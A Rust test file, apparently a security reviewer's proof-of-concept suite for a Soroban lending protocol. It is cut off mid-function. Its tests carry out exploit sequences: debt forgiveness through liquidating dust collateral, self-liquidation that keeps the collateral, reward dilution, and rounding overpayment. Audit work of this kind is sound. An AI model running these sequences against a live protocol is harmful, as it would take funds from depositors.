//! Reviewer A proofs (hunt run K2). Each test PASSES by asserting the odd / bad outcome.
#![allow(dead_code, unused_variables, unused_imports)]

use super::*;
use soroban_sdk::testutils::{Address as _, Ledger};
use soroban_sdk::{token, Address, Env, Vec};

pub const ONE: u128 = 10_000_000; // 1 whole token at 7 decimals
pub const WAD_: u128 = 1_000_000_000_000_000_000;

pub fn set_price(s: &Setup, asset: &Address, price: u128) {
    let a = OracleAsset::Stellar(asset.clone());
    s.oracle.reset_circuit_breaker(&s.admin, &a);
    s.oracle.set_manual_override(
        &s.admin,
        &a,
        &Some(price),
        &Some(s.env.ledger().timestamp() + 604_800),
    );
}

pub fn new_reserve(s: &Setup, ltv: u32, lt: u32) -> (Address, Address, Address) {
    Setup::register_reserve(
        s.env,
        &s.admin,
        &s.pool_configurator,
        &s.router,
        &s.router_addr,
        &s.oracle,
        &s.interest_rate_strategy,
        ltv,
        lt,
    )
}

/// Mint `amount` of `asset` to `who`, approve router, and supply on their behalf.
pub fn fund_and_supply(s: &Setup, who: &Address, asset: &Address, amount: u128) {
    let mint = token::StellarAssetClient::new(s.env, asset);
    let tok = token::Client::new(s.env, asset);
    mint.mint(who, &(amount as i128));
    tok.approve(who, &s.router_addr, &(amount as i128), &(s.env.ledger().sequence() + 100_000));
    s.router.supply(who, asset, &amount, who, &0u32);
}

pub fn fund_and_approve(s: &Setup, who: &Address, asset: &Address, amount: u128) {
    let mint = token::StellarAssetClient::new(s.env, asset);
    let tok = token::Client::new(s.env, asset);
    mint.mint(who, &(amount as i128));
    tok.approve(who, &s.router_addr, &(amount as i128), &(s.env.ledger().sequence() + 100_000));
}

pub fn rid(s: &Setup, asset: &Address) -> u32 {
    s.router.get_reserve_data(asset).id
}

pub fn coll_bit(s: &Setup, user: &Address, asset: &Address) -> bool {
    let cfg = s.router.get_user_configuration(user);
    (cfg.data >> (rid(s, asset) * 2)) & 1 == 1
}

pub fn borrow_bit(s: &Setup, user: &Address, asset: &Address) -> bool {
    let cfg = s.router.get_user_configuration(user);
    (cfg.data >> (rid(s, asset) * 2 + 1)) & 1 == 1
}

pub fn active_count(data: u128) -> u32 {
    let mut c = 0;
    for i in 0..64 {
        if (data >> (2 * i)) & 0b11 != 0 {
            c += 1;
        }
    }
    c
}

// ---------------------------------------------------------------------------------------------
// A-S01: liquidation_call exhausting ONE small collateral writes off ALL remaining debt as deficit
// although the borrower keeps a large second collateral (liquidation.rs:580-612).
// ---------------------------------------------------------------------------------------------
#[test]
fn hunt_as01_single_collateral_cap_forgives_all_debt() {
    let env = Env::default();
    let s = Setup::new(&env);
    let (asset_c, a_token_c, debt_token_c) = new_reserve(&s, 8000, 8500);
    fund_and_supply(&s, &s.liquidity_provider, &asset_c, 1_000_000 * ONE);

    // borrower: 1000 A ($1000, LT 85%) + 10 B ($10), borrows 800 C
    s.router.supply(&s.user, &s.asset_a, &(1000 * ONE), &s.user, &0u32);
    s.router.supply(&s.user, &s.asset_b, &(10 * ONE), &s.user, &0u32);
    s.router.borrow(&s.user, &asset_c, &(800 * ONE), &1u32, &0u32, &s.user);

    // C price +10% -> HF slightly below 1
    set_price(&s, &asset_c, PRICE_ONE_DOLLAR * 11 / 10);
    let hf = s.router.get_user_account_data(&s.user).health_factor;
    assert!(hf < WAD_ && hf > WAD_ * 95 / 100, "HF just below 1: {}", hf);

    // any liquidator targets the dust collateral B
    let liq = Address::generate(&env);
    fund_and_approve(&s, &liq, &asset_c, 100 * ONE);
    s.router.liquidation_call(&liq, &s.asset_b, &asset_c, &s.user, &(20 * ONE), &false);

    let debt_c = debt_token::Client::new(&env, &debt_token_c);
    let a_a = a_token::Client::new(&env, &s.a_token_a);
    // all C debt erased although user still has $1000 of A collateral
    assert_eq!(debt_c.balance(&s.user), 0);
    let deficit = s.router.get_reserve_deficit(&asset_c);
    assert!(deficit > 790 * ONE, "deficit {}", deficit);
    // borrower withdraws all of A and keeps the 800 C
    let got = s.router.withdraw(&s.user, &s.asset_a, &u128::MAX, &s.user);
    assert!(got >= 1000 * ONE - 1);
    assert_eq!(token::Client::new(&env, &asset_c).balance(&s.user), (800 * ONE) as i128);
}

// ---------------------------------------------------------------------------------------------
// A-S02: an unsolicited aToken dust transfer re-enables a collateral the recipient switched off
// (router.rs validate_and_finalize_transfer, receiver branch).
// ---------------------------------------------------------------------------------------------
#[test]
fn hunt_as02_dust_transfer_reenables_disabled_collateral() {
    let env = Env::default();
    let s = Setup::new(&env);
    s.router.supply(&s.user, &s.asset_b, &(500 * ONE), &s.user, &0u32);
    s.router.set_user_use_reserve_as_coll(&s.user, &s.asset_b, &false);
    assert!(!coll_bit(&s, &s.user, &s.asset_b));

    // attacker (LP holds aB) sends 1 unit of aB
    let a_b = a_token::Client::new(&env, &s.a_token_b);
    a_b.transfer(&s.liquidity_provider, &s.user, &1i128);
    assert!(coll_bit(&s, &s.user, &s.asset_b), "collateral was re-enabled by a third party");
}

// ---------------------------------------------------------------------------------------------
// A-S03: set_user_use_reserve_as_coll(true) never checks MAX_USER_RESERVES (15) nor a balance.
// ---------------------------------------------------------------------------------------------
fn as03_measure(n_extra: usize) -> (u32, u64, u64) {
    let env = Env::default();
    let s = Setup::new(&env);
    let mut extra: std::vec::Vec<Address> = std::vec::Vec::new();
    for _ in 0..n_extra {
        let (asset, _, _) = new_reserve(&s, 8000, 8500);
        extra.push(asset);
    }
    let bob = Address::generate(&env);
    fund_and_supply(&s, &bob, &s.asset_a, 10_000 * ONE);
    s.router.borrow(&bob, &s.asset_b, &(7000 * ONE), &1u32, &0u32, &bob);
    // zero-balance collateral flags: no balance needed, no MAX_USER_RESERVES check
    for a in extra.iter() {
        s.router.set_user_use_reserve_as_coll(&bob, a, &true);
    }
    let n = active_count(s.router.get_user_configuration(&bob).data);
    set_price(&s, &s.asset_a, PRICE_ONE_DOLLAR * 80 / 100);
    let liq = Address::generate(&env);
    fund_and_approve(&s, &liq, &s.asset_b, 1000 * ONE);
    env.cost_estimate().budget().reset_unlimited();
    s.router.liquidation_call(&liq, &s.asset_a, &s.asset_b, &bob, &(1000 * ONE), &false);
    let cpu = env.cost_estimate().budget().cpu_instruction_cost();
    let mem = env.cost_estimate().budget().memory_bytes_cost();
    std::println!("AS03 liquidation_call with {} active reserves: cpu={} mem={}", n, cpu, mem);
    (n, cpu, mem)
}

#[test]
fn hunt_as03_enable_collateral_bypasses_max_user_reserves() {
    let (n0, cpu0, mem0) = as03_measure(0);
    let (n1, cpu1, mem1) = as03_measure(18);
    let (n2, cpu2, mem2) = as03_measure(40);
    assert_eq!(n0, 2);
    assert!(n1 > 15 && n2 > 15, "MAX_USER_RESERVES (15) exceeded: {} / {}", n1, n2);
    // Soroban per-tx limits: 100M cpu instructions, 40 MiB (41_943_040 bytes) memory.
    assert!(mem2 > 41_943_040, "liquidation memory {} above tx limit", mem2);
    assert!(mem0 < mem1 && mem1 < mem2);
}

// ---------------------------------------------------------------------------------------------
// A-S04: global pause does not stop aToken transfers (no is_paused check in
// validate_and_finalize_transfer / a-token transfer_internal).
// ---------------------------------------------------------------------------------------------
#[test]
fn hunt_as04_atoken_transfer_works_while_protocol_paused() {
    let env = Env::default();
    let s = Setup::new(&env);
    s.router.supply(&s.user, &s.asset_a, &(500 * ONE), &s.user, &0u32);
    s.router.pause(&s.admin);
    assert!(s.router.is_paused());
    // supply / withdraw are blocked
    assert!(s.router.try_withdraw(&s.user, &s.asset_a, &(1 * ONE), &s.user).is_err());
    // but moving the aTokens works
    let other = Address::generate(&env);
    let a_a = a_token::Client::new(&env, &s.a_token_a);
    a_a.transfer(&s.user, &other, &((100 * ONE) as i128));
    assert!(a_a.balance(&other) >= (100 * ONE - 1) as i128);
}

// ---------------------------------------------------------------------------------------------
// A-S05: global pause does not stop set_user_use_reserve_as_coll.
// ---------------------------------------------------------------------------------------------
#[test]
fn hunt_as05_collateral_toggle_works_while_protocol_paused() {
    let env = Env::default();
    let s = Setup::new(&env);
    s.router.supply(&s.user, &s.asset_a, &(500 * ONE), &s.user, &0u32);
    s.router.pause(&s.admin);
    s.router.set_user_use_reserve_as_coll(&s.user, &s.asset_a, &false);
    assert!(!coll_bit(&s, &s.user, &s.asset_a));
    s.router.set_user_use_reserve_as_coll(&s.user, &s.asset_b, &true);
    assert!(coll_bit(&s, &s.user, &s.asset_b));
}

// =============================================================================================
// Mock whitelisted swap handler (pays `amount_in * num / den` of `to` from its own balance).
// Interface taken from contracts/shared/src/dex.rs swap_via_handler (execute_swap(from,to,amount_in,min_out,recipient)).
// =============================================================================================
use soroban_sdk::{contract, contractimpl, symbol_short};

#[contract]
pub struct HuntSwapHandler;

#[contractimpl]
impl HuntSwapHandler {
    pub fn set_rate(env: Env, num: u128, den: u128) {
        env.storage().instance().set(&symbol_short!("num"), &num);
        env.storage().instance().set(&symbol_short!("den"), &den);
    }
    pub fn execute_swap(
        env: Env,
        _from: Address,
        to: Address,
        amount_in: u128,
        _min_out: u128,
        recipient: Address,
    ) -> u128 {
        let num: u128 = env.storage().instance().get(&symbol_short!("num")).unwrap_or(1);
        let den: u128 = env.storage().instance().get(&symbol_short!("den")).unwrap_or(1);
        let out = amount_in * num / den;
        token::Client::new(&env, &to).transfer(&env.current_contract_address(), &recipient, &(out as i128));
        out
    }
}

pub fn make_handler(s: &Setup, fund: &[&Address], num: u128, den: u128) -> Address {
    let h = s.env.register(HuntSwapHandler, ());
    HuntSwapHandlerClient::new(s.env, &h).set_rate(&num, &den);
    for a in fund {
        token::StellarAssetClient::new(s.env, a).mint(&h, &((10_000_000 * ONE) as i128));
    }
    let mut wl = Vec::new(s.env);
    wl.push_back(h.clone());
    s.router.set_swap_handler_whitelist(&wl);
    h
}

// ---------------------------------------------------------------------------------------------
// A-S06: self-liquidation with receive_a_token=true: aTokens "move" user->user, the router counts
// them as removed, clears the collateral bit and books the rest of the debt as deficit while the
// borrower keeps (almost) all of the collateral (liquidation.rs:485-487, 562-569, 580-612).
// ---------------------------------------------------------------------------------------------
#[test]
fn hunt_as06_self_liquidation_receive_atoken_keeps_collateral_and_books_deficit() {
    let env = Env::default();
    let s = Setup::new(&env);
    s.router.supply(&s.user, &s.asset_a, &(1000 * ONE), &s.user, &0u32);
    s.router.borrow(&s.user, &s.asset_b, &(800 * ONE), &1u32, &0u32, &s.user);
    set_price(&s, &s.asset_a, PRICE_ONE_DOLLAR * 83 / 100);
    let hf = s.router.get_user_account_data(&s.user).health_factor;
    assert!(hf < WAD_);

    let a_a = a_token::Client::new(&env, &s.a_token_a);
    let d_b = debt_token::Client::new(&env, &s.debt_token_b);
    let b_tok = token::Client::new(&env, &s.asset_b);
    let a_before = a_a.balance(&s.user);
    let b_wallet_before = b_tok.balance(&s.user);

    // user liquidates himself, receiving aTokens
    s.router.liquidation_call(&s.user, &s.asset_a, &s.asset_b, &s.user, &(800 * ONE), &true);

    let paid = (b_wallet_before - b_tok.balance(&s.user)) as u128;
    let a_after = a_a.balance(&s.user);
    std::println!("AS06 paid={} debt_before=800e7 aA before={} after={} deficit={}", paid, a_before, a_after, s.router.get_reserve_deficit(&s.asset_b));
    assert_eq!(d_b.balance(&s.user), 0, "all debt gone");
    assert!(paid < 800 * ONE, "paid less than the debt");
    assert!(a_after as u128 > 990 * ONE, "kept ~all collateral aTokens");
    assert!(s.router.get_reserve_deficit(&s.asset_b) > 0, "deficit booked while collateral remains");
    assert!(!coll_bit(&s, &s.user, &s.asset_a), "collateral bit cleared although balance > 0");
}

// ---------------------------------------------------------------------------------------------
// A-S07: swap_collateral force-enables the destination reserve as collateral even when the user
// had switched that reserve off (swap.rs:319).
// ---------------------------------------------------------------------------------------------
#[test]
fn hunt_as07_swap_collateral_reenables_disabled_destination() {
    let env = Env::default();
    let s = Setup::new(&env);
    let h = make_handler(&s, &[&s.asset_a, &s.asset_b], 1, 1);
    s.router.supply(&s.user, &s.asset_a, &(500 * ONE), &s.user, &0u32);
    s.router.supply(&s.user, &s.asset_b, &(500 * ONE), &s.user, &0u32);
    s.router.set_user_use_reserve_as_coll(&s.user, &s.asset_b, &false);
    assert!(!coll_bit(&s, &s.user, &s.asset_b));
    s.router.swap_collateral(&s.user, &s.asset_a, &s.asset_b, &(100 * ONE), &1u128, &Some(h));
    assert!(coll_bit(&s, &s.user, &s.asset_b), "destination collateral silently re-enabled");
}

// ---------------------------------------------------------------------------------------------
// A-S08: two-step flash liquidation pays the aToken back only once: the flash-loaned debt asset
// is returned but the borrower's debt burn is never funded; the router keeps the swap proceeds
// (flash_loan.rs execute_liquidation_callback, repay transfer of debt_to_cover).
// ---------------------------------------------------------------------------------------------
#[test]
fn hunt_as08_flash_liquidation_repays_once_strands_funds_in_router() {
    let env = Env::default();
    let s = Setup::new(&env);
    s.router.supply(&s.user, &s.asset_a, &(1000 * ONE), &s.user, &0u32);
    s.router.borrow(&s.user, &s.asset_b, &(700 * ONE), &1u32, &0u32, &s.user);
    set_price(&s, &s.asset_a, PRICE_ONE_DOLLAR * 80 / 100);
    let h = make_handler(&s, &[&s.asset_b], 8, 10);

    let b_tok = token::Client::new(&env, &s.asset_b);
    let d_b = debt_token::Client::new(&env, &s.debt_token_b);
    let atoken_b_underlying_before = b_tok.balance(&s.a_token_b);
    let debt_before = d_b.balance(&s.user);

    let liq = Address::generate(&env);
    s.router.prepare_liquidation(&liq, &s.user, &s.asset_b, &s.asset_a, &(700 * ONE), &0u128, &Some(h.clone()));
    s.router.execute_liquidation(&liq, &s.user, &s.asset_b, &s.asset_a, &(env.ledger().timestamp() + 100));

    let debt_after = d_b.balance(&s.user);
    let atoken_b_underlying_after = b_tok.balance(&s.a_token_b);
    let router_b = b_tok.balance(&s.router_addr);
    std::println!("AS08 debt {}->{} aToken underlying {}->{} router holds {}", debt_before, debt_after, atoken_b_underlying_before, atoken_b_underlying_after, router_b);
    assert_eq!(debt_after, 0);
    assert_eq!(atoken_b_underlying_after, atoken_b_underlying_before, "no repayment reached the pool");
    assert_eq!(router_b, (700 * ONE) as i128, "debt_to_cover stranded in router");
}

// ---------------------------------------------------------------------------------------------
// A-S09: execute_liquidation (router.rs:1003-1040) also writes off ALL remaining debt when ONE
// selected collateral is exhausted, although the borrower holds other collateral.
// ---------------------------------------------------------------------------------------------
#[test]
fn hunt_as09_execute_liquidation_single_collateral_cap_forgives_all_debt() {
    let env = Env::default();
    let s = Setup::new(&env);
    let (asset_c, _a_c, debt_token_c) = new_reserve(&s, 8000, 8500);
    fund_and_supply(&s, &s.liquidity_provider, &asset_c, 1_000_000 * ONE);
    s.router.supply(&s.user, &s.asset_a, &(1000 * ONE), &s.user, &0u32);
    s.router.supply(&s.user, &s.asset_b, &(10 * ONE), &s.user, &0u32);
    s.router.borrow(&s.user, &asset_c, &(800 * ONE), &1u32, &0u32, &s.user);
    set_price(&s, &asset_c, PRICE_ONE_DOLLAR * 11 / 10);
    assert!(s.router.get_user_account_data(&s.user).health_factor < WAD_);
    let h = make_handler(&s, &[&asset_c], 10, 11);

    let liq = Address::generate(&env);
    s.router.prepare_liquidation(&liq, &s.user, &asset_c, &s.asset_b, &(20 * ONE), &0u128, &Some(h.clone()));
    s.router.execute_liquidation(&liq, &s.user, &asset_c, &s.asset_b, &(env.ledger().timestamp() + 100));

    let d_c = debt_token::Client::new(&env, &debt_token_c);
    assert_eq!(d_c.balance(&s.user), 0, "all C debt erased");
    assert!(s.router.get_reserve_deficit(&asset_c) > 790 * ONE);
    let got = s.router.withdraw(&s.user, &s.asset_a, &u128::MAX, &s.user);
    assert!(got >= 1000 * ONE - 1, "borrower withdraws the untouched collateral");
    assert_eq!(token::Client::new(&env, &asset_c).balance(&s.user), (800 * ONE) as i128);
}

// ---------------------------------------------------------------------------------------------
// A-S10: aToken.handle_incentives_action passes the POST-action total_supply_scaled
// (a-token contract.rs:767-769, called after the balance write in mint_scaled:249). A large
// deposit therefore dilutes the reward index for the whole period since the last update and
// erases the rewards honest suppliers already earned.
// ---------------------------------------------------------------------------------------------
fn as10_alice_rewards(attack: bool) -> u128 {
    let env = Env::default();
    let s = Setup::new(&env);
    let (asset_c, a_token_c, _d) = new_reserve(&s, 8000, 8500);
    let inc = env.register(incentives::WASM, ());
    let inc_c = incentives::Client::new(&env, &inc);
    inc_c.initialize(&s.admin, &s.router_addr);
    let reward = env.register_stellar_asset_contract_v2(s.admin.clone()).address();
    inc_c.configure_asset_rewards(&s.admin, &a_token_c, &reward, &0u32, &1_000_000u128, &0u64);
    s.router.set_incentives_contract(&inc);

    let alice = Address::generate(&env);
    fund_and_supply(&s, &alice, &asset_c, 1000 * ONE);
    env.ledger().with_mut(|l| l.timestamp += 86_400);
    set_price(&s, &asset_c, PRICE_ONE_DOLLAR);
    if attack {
        let whale = Address::generate(&env);
        fund_and_supply(&s, &whale, &asset_c, 1_000_000 * ONE);
        // whale can leave in the same ledger
        s.router.withdraw(&whale, &asset_c, &u128::MAX, &whale);
    }
    // alice touches her position -> rewards for the day are settled
    fund_and_supply(&s, &alice, &asset_c, 1 * ONE);
    inc_c.get_user_accrued_rewards(&a_token_c, &reward, &alice, &0u32)
}

#[test]
fn hunt_as10_post_action_total_supply_dilutes_rewards() {
    let honest = as10_alice_rewards(false);
    let attacked = as10_alice_rewards(true);
    std::println!("AS10 alice day rewards honest={} attacked={}", honest, attacked);
    assert!(honest > 0);
    assert!(attacked * 100 < honest, "a same-ledger deposit/withdraw wiped >99% of alice's rewards");
}

// ---------------------------------------------------------------------------------------------
// A-S11: protocol reserves subtract the deficit twice: the bad-debt burn already lowers
// total_borrow (so raw reserves fall by D) and then the deficit D is subtracted again
// (calculation.rs get_protocol_reserves:1265-1267, treasury.rs collect_protocol_reserves:57-58).
// ---------------------------------------------------------------------------------------------
#[test]
fn hunt_as11_protocol_reserves_subtract_deficit_twice() {
    let env = Env::default();
    let s = Setup::new(&env);
    let bob = Address::generate(&env);
    fund_and_supply(&s, &bob, &s.asset_a, 100_000_000 * ONE);
    s.router.borrow(&bob, &s.asset_b, &(50_000_000 * ONE), &1u32, &0u32, &bob);
    env.ledger().with_mut(|l| l.timestamp += 3 * 31_536_000);
    set_price(&s, &s.asset_a, PRICE_ONE_DOLLAR);
    set_price(&s, &s.asset_b, PRICE_ONE_DOLLAR);
    let r_before = s.router.get_protocol_reserves(&s.asset_b);

    let carol = Address::generate(&env);
    fund_and_supply(&s, &carol, &s.asset_a, 5 * ONE);
    s.router.borrow(&carol, &s.asset_b, &(4 * ONE), &1u32, &0u32, &carol);
    set_price(&s, &s.asset_a, PRICE_ONE_DOLLAR * 83 / 100);
    let liq = Address::generate(&env);
    fund_and_approve(&s, &liq, &s.asset_b, 1000 * ONE);
    s.router.liquidation_call(&liq, &s.asset_a, &s.asset_b, &carol, &(4 * ONE), &false);
    let d = s.router.get_reserve_deficit(&s.asset_b);
    let r_after = s.router.get_protocol_reserves(&s.asset_b);
    std::println!("AS11 reserves before={} after={} deficit={} drop={}", r_before, r_after, d, r_before - r_after);
    assert!(d > 0 && r_before > 3 * d);
    // the real loss is D; reported collectible reserves drop by ~2*D
    assert!(r_before - r_after >= 2 * d - 2, "deficit counted twice");
}

// ---------------------------------------------------------------------------------------------
// A-S12: withdraw(u128::MAX) pays ray_mul HALF-UP of the scaled balance while the burn is capped
// at the scaled balance: the pool pays out more than the burned shares are worth
// (operations.rs withdraw:181-190 + a-token burn_scaled cap:281-283).
// ---------------------------------------------------------------------------------------------
#[test]
fn hunt_as12_withdraw_max_pays_rounded_up_value() {
    let env = Env::default();
    let s = Setup::new(&env);
    let bob = Address::generate(&env);
    fund_and_supply(&s, &bob, &s.asset_a, 100_000_000 * ONE);
    s.router.borrow(&bob, &s.asset_b, &(50_000_000 * ONE), &1u32, &0u32, &bob);
    env.ledger().with_mut(|l| l.timestamp += 31_536_000);
    set_price(&s, &s.asset_a, PRICE_ONE_DOLLAR);
    set_price(&s, &s.asset_b, PRICE_ONE_DOLLAR);
    s.router.update_reserve_state(&s.asset_b);
    let idx = s.router.get_current_liquidity_index(&s.asset_b);
    assert!(idx > 1_000_000_000_000_000_000_000_000_000);
    let a_b = a_token::Client::new(&env, &s.a_token_b);
    let b_tok = token::Client::new(&env, &s.asset_b);
    let mut hits = 0u32;
    for k in 0..40u128 {
        let alice = Address::generate(&env);
        let x = 10_000_000 * (k + 1) + 7 * k;
        fund_and_supply(&s, &alice, &s.asset_b, x);
        let sc = a_b.scaled_balance_of(&alice) as u128;
        let ray = 1_000_000_000_000_000_000_000_000_000u128;
        let floor = sc * idx / ray;
        let before = b_tok.balance(&alice);
        let got = s.router.withdraw(&alice, &s.asset_b, &u128::MAX, &alice);
        assert_eq!(a_b.scaled_balance_of(&alice), 0);
        assert_eq!((b_tok.balance(&alice) - before) as u128, got);
        if got > floor {
            hits += 1;
        }
    }
    std::println!("AS12 idx={} withdrawals paid above share value: {}/40", idx, hits);
    assert!(hits > 0, "pool paid more than the burned shares were worth");
}

// ---------------------------------------------------------------------------------------------
// A-S13: account liquidation threshold is CEIL-rounded (calculation.rs:369-378) so the reported
// HF is above the exact weighted value for mixed collateral.
// ---------------------------------------------------------------------------------------------
#[test]
fn hunt_as13_ceil_threshold_overstates_health_factor() {
    let env = Env::default();
    let s = Setup::new(&env);
    s.router.supply(&s.user, &s.asset_a, &(2 * ONE), &s.user, &0u32);
    s.router.supply(&s.user, &s.asset_b, &(1 * ONE), &s.user, &0u32);
    s.router.borrow(&s.user, &s.asset_a, &(1 * ONE), &1u32, &0u32, &s.user);
    let d = s.router.get_user_account_data(&s.user);
    // exact weighted threshold = (2*8500 + 1*6500)/3 = 7833.33 bps
    assert_eq!(d.current_liquidation_threshold, 7834);
    let exact_hf = d.total_collateral_base * 23500 / 3 / 10000 * WAD_ / d.total_debt_base;
    std::println!("AS13 reported hf={} exact hf={}", d.health_factor, exact_hf);
    assert!(d.health_factor > exact_hf);
}

// ---------------------------------------------------------------------------------------------
// A-S14 (outside dependency, SAC): the router assumes the aToken's underlying balance only moves
// through protocol flows. For a clawback-enabled Stellar asset the issuer can claw back from the
// aToken contract balance (soroban-env-host SAC contract.rs:295 clawback, balance.rs:124 flag set
// on balance creation), leaving aToken supply unbacked and withdrawals failing.
// ---------------------------------------------------------------------------------------------
#[test]
fn hunt_as14_sac_issuer_clawback_from_atoken_unbacks_supply() {
    use soroban_sdk::testutils::IssuerFlags;
    let env = Env::default();
    let s = Setup::new(&env);
    let issuer_admin = Address::generate(&env);
    let sac = env.register_stellar_asset_contract_v2(issuer_admin.clone());
    sac.issuer().set_flag(IssuerFlags::RevocableFlag);
    sac.issuer().set_flag(IssuerFlags::ClawbackEnabledFlag);
    let asset = sac.address();
    let a_tok = env.register(a_token::WASM, ());
    a_token::Client::new(&env, &a_tok).initialize(&s.admin, &asset, &s.router_addr,
        &String::from_str(&env, "a"), &String::from_str(&env, "a"), &ASSET_DECIMALS);
    let d_tok = env.register(debt_token::WASM, ());
    debt_token::Client::new(&env, &d_tok).initialize(&s.admin, &asset, &s.router_addr,
        &String::from_str(&env, "d"), &String::from_str(&env, "d"), &ASSET_DECIMALS);
    let params = kinetic_router::InitReserveParams {
        decimals: ASSET_DECIMALS, ltv: 8000, liquidation_threshold: 8500, liquidation_bonus: 500,
        reserve_factor: 1000, supply_cap: 0, borrow_cap: 0, borrowing_enabled: true, flashloan_enabled: true,
    };
    s.router.init_reserve(&s.pool_configurator, &asset, &a_tok, &d_tok, &s.interest_rate_strategy, &s.treasury, &params);
    let ae = OracleAsset::Stellar(asset.clone());
    s.oracle.add_asset(&s.admin, &ae);
    s.oracle.set_manual_override(&s.admin, &ae, &Some(PRICE_ONE_DOLLAR), &Some(env.ledger().timestamp() + 604_800));

    let alice = Address::generate(&env);
    fund_and_supply(&s, &alice, &asset, 1000 * ONE);
    // issuer claws back from the aToken contract's balance
    token::StellarAssetClient::new(&env, &asset).clawback(&a_tok, &((1000 * ONE) as i128));
    assert_eq!(token::Client::new(&env, &asset).balance(&a_tok), 0);
    assert!(a_token::Client::new(&env, &a_tok).balance(&alice) >= (1000 * ONE - 1) as i128);
    assert!(s.router.try_withdraw(&alice, &asset, &u128::MAX, &alice).is_err());
}

// =============================================================================================
// Claim proofs (each runs the seen-item proof that asserts the bad outcome)
// =============================================================================================
#[test]
fn hunt_a01_flash_liquidation_repays_once() { hunt_as08_flash_liquidation_repays_once_strands_funds_in_router(); }
#[test]
fn hunt_a02_execute_liquidation_forgives_all_debt() { hunt_as09_execute_liquidation_single_collateral_cap_forgives_all_debt(); }
#[test]
fn hunt_a03_atoken_transfer_ignores_global_pause() { hunt_as04_atoken_transfer_works_while_protocol_paused(); }
#[test]
fn hunt_a04_enable_collateral_bypasses_max_user_reserves() { hunt_as03_enable_collateral_bypasses_max_user_reserves(); }
#[test]
fn hunt_a05_post_action_total_supply_dilutes_rewards() { hunt_as10_post_action_total_supply_dilutes_rewards(); }
#[test]
fn hunt_a06_self_liquidation_receive_atoken() { hunt_as06_self_liquidation_receive_atoken_keeps_collateral_and_books_deficit(); }
#[test]
fn hunt_a07_collateral_toggle_ignores_global_pause() { hunt_as05_collateral_toggle_works_while_protocol_paused(); }
#[test]
fn hunt_a08_swap_collateral_reenables_destination() { hunt_as07_swap_collateral_reenables_disabled_destination(); }
#[test]
fn hunt_a09_protocol_reserves_deficit_twice() { hunt_as11_protocol_reserves_subtract_deficit_twice(); }
#[test]
fn hunt_a10_ceil_threshold_overstates_hf() { hunt_as13_ceil_threshold_overstates_health_factor(); }
#[test]
fn hunt_a11_sac_clawback_unbacks_supply() { hunt_as14_sac_issuer_clawback_from_atoken_unbacks_supply(); }

// ---------------------------------------------------------------------------------------------
// A-S15 (outside dependency, SEP-41 tokens): supply credits the requested `amount`
// (operations.rs supply:74-98) instead of the balance received by the aToken. Minimal model of a
// SEP-41 token that keeps a 1% fee inside transfer_from (SEP-41 sep/sep-0041.md defines only the
// interface; it does not forbid fees). Result is mock-only.
// ---------------------------------------------------------------------------------------------
#[contract]
pub struct HuntFeeToken;

#[contractimpl]
impl HuntFeeToken {
    pub fn mint(env: Env, to: Address, amount: i128) {
        let b: i128 = env.storage().persistent().get(&to).unwrap_or(0);
        env.storage().persistent().set(&to, &(b + amount));
    }
    pub fn balance(env: Env, id: Address) -> i128 {
        env.storage().persistent().get(&id).unwrap_or(0)
    }
    pub fn decimals(_env: Env) -> u32 { 7 }
    pub fn approve(_env: Env, _from: Address, _spender: Address, _amount: i128, _exp: u32) {}
    pub fn transfer(env: Env, from: Address, to: Address, amount: i128) {
        from.require_auth();
        let fb: i128 = env.storage().persistent().get(&from).unwrap_or(0);
        assert!(fb >= amount);
        env.storage().persistent().set(&from, &(fb - amount));
        let tb: i128 = env.storage().persistent().get(&to).unwrap_or(0);
        env.storage().persistent().set(&to, &(tb + amount));
    }
    pub fn transfer_from(env: Env, spender: Address, from: Address, to: Address, amount: i128) {
        spender.require_auth();
        let fb: i128 = env.storage().persistent().get(&from).unwrap_or(0);
        assert!(fb >= amount);
        env.storage().persistent().set(&from, &(fb - amount));
        let tb: i128 = env.storage().persistent().get(&to).unwrap_or(0);
        env.storage().persistent().set(&to, &(tb + amount * 99 / 100));
    }
}

#[test]
fn hunt_as15_fee_on_transfer_underlying_makes_last_withdrawer_lose() {
    let env = Env::default();
    let s = Setup::new(&env);
    let asset = env.register(HuntFeeToken, ());
    let ft = HuntFeeTokenClient::new(&env, &asset);
    let a_tok = env.register(a_token::WASM, ());
    a_token::Client::new(&env, &a_tok).initialize(&s.admin, &asset, &s.router_addr,
        &String::from_str(&env, "a"), &String::from_str(&env, "a"), &ASSET_DECIMALS);
    let d_tok = env.register(debt_token::WASM, ());
    debt_token::Client::new(&env, &d_tok).initialize(&s.admin, &asset, &s.router_addr,
        &String::from_str(&env, "d"), &String::from_str(&env, "d"), &ASSET_DECIMALS);
    let params = kinetic_router::InitReserveParams {
        decimals: ASSET_DECIMALS, ltv: 8000, liquidation_threshold: 8500, liquidation_bonus: 500,
        reserve_factor: 1000, supply_cap: 0, borrow_cap: 0, borrowing_enabled: true, flashloan_enabled: true,
    };
    s.router.init_reserve(&s.pool_configurator, &asset, &a_tok, &d_tok, &s.interest_rate_strategy, &s.treasury, &params);
    let ae = OracleAsset::Stellar(asset.clone());
    s.oracle.add_asset(&s.admin, &ae);
    s.oracle.set_manual_override(&s.admin, &ae, &Some(PRICE_ONE_DOLLAR), &Some(env.ledger().timestamp() + 604_800));

    let alice = Address::generate(&env);
    let bob = Address::generate(&env);
    ft.mint(&alice, &((1000 * ONE) as i128));
    ft.mint(&bob, &((1000 * ONE) as i128));
    s.router.supply(&alice, &asset, &(1000 * ONE), &alice, &0u32);
    s.router.supply(&bob, &asset, &(1000 * ONE), &bob, &0u32);
    assert_eq!(ft.balance(&a_tok), (1980 * ONE) as i128);
    s.router.withdraw(&alice, &asset, &u128::MAX, &alice);
    assert_eq!(ft.balance(&alice), (1000 * ONE) as i128, "first withdrawer gets the full amount");
    assert!(s.router.try_withdraw(&bob, &asset, &u128::MAX, &bob).is_err(), "last withdrawer is stuck");
}

#[test]
fn hunt_a12_fee_on_transfer_underlying_unbacked_supply() { hunt_as15_fee_on_transfer_underlying_makes_last_withdrawer_lose(); }

// Strengthening A-08: the re-enabled B is then seized; with the user's "disabled" setting kept,
// a liquidation on B is refused.
fn a08_s2_run(keep_disabled: bool) -> (i128, i128, bool) {
    let env = Env::default();
    let s = Setup::new(&env);
    let (asset_c, _ac, _dc) = new_reserve(&s, 8000, 8500);
    fund_and_supply(&s, &s.liquidity_provider, &asset_c, 1_000_000 * ONE);
    let h = make_handler(&s, &[&s.asset_a, &s.asset_b], 1, 1);
    let bob = Address::generate(&env);
    fund_and_supply(&s, &bob, &s.asset_a, 10_000 * ONE);
